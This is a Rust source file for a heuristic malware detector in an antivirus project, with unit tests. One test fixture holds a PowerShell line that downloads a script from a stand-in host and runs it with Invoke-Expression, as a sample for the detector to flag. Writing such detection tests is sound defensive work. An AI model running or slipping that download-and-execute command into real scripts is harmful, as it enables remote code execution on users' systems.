//! Scanner integration for the heuristic engine.

use openav_analyzer::analyze_with_path;
use openav_core::{Detection, Detector, FileScanInput};

use crate::engine::HeuristicEngine;

/// Runs heuristic scoring over each scanned file's bounded header.
///
/// The detector never claims a file is malware: findings are classified as
/// suspicious and include the rules that produced the score.
#[derive(Debug, Clone, Default)]
pub struct HeuristicDetector {
    engine: HeuristicEngine,
}

impl HeuristicDetector {
    /// Creates a detector from an explicit engine.
    #[must_use]
    pub fn new(engine: HeuristicEngine) -> Self {
        Self { engine }
    }

    /// Creates a detector with the built-in rules.
    #[must_use]
    pub fn with_default_rules() -> Self {
        Self::new(HeuristicEngine::default())
    }

    /// Returns the underlying engine.
    #[must_use]
    pub fn engine(&self) -> &HeuristicEngine {
        &self.engine
    }
}

impl Detector for HeuristicDetector {
    fn name(&self) -> &str {
        "heuristics"
    }

    fn inspect(&self, input: &FileScanInput<'_>) -> Vec<Detection> {
        let analysis = analyze_with_path(input.header, input.size, input.path);
        self.engine
            .detection(&analysis)
            .map(|detection| detection.with_location(input.path.display().to_string()))
            .into_iter()
            .collect()
    }
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use openav_core::{Detector, FileScanInput};

    use super::HeuristicDetector;

    #[test]
    fn flags_suspicious_script() {
        let content = b"$c = New-Object Net.WebClient\nInvoke-Expression $c.DownloadString('http://example.invalid/x')\n";
        let detector = HeuristicDetector::with_default_rules();
        let detections = detector.inspect(&FileScanInput {
            path: Path::new("loader.ps1"),
            size: content.len() as u64,
            sha256: [0u8; 32],
            header: content,
        });
        assert_eq!(detections.len(), 1);
        assert_eq!(detections[0].detector, openav_core::DetectorKind::Heuristic);
        assert_eq!(detections[0].location.as_deref(), Some("loader.ps1"));
    }

    #[test]
    fn ignores_clean_script() {
        let content = b"#!/bin/sh\necho hello\n";
        let detector = HeuristicDetector::with_default_rules();
        let detections = detector.inspect(&FileScanInput {
            path: Path::new("hello.sh"),
            size: content.len() as u64,
            sha256: [0u8; 32],
            header: content,
        });
        assert!(detections.is_empty());
    }
}
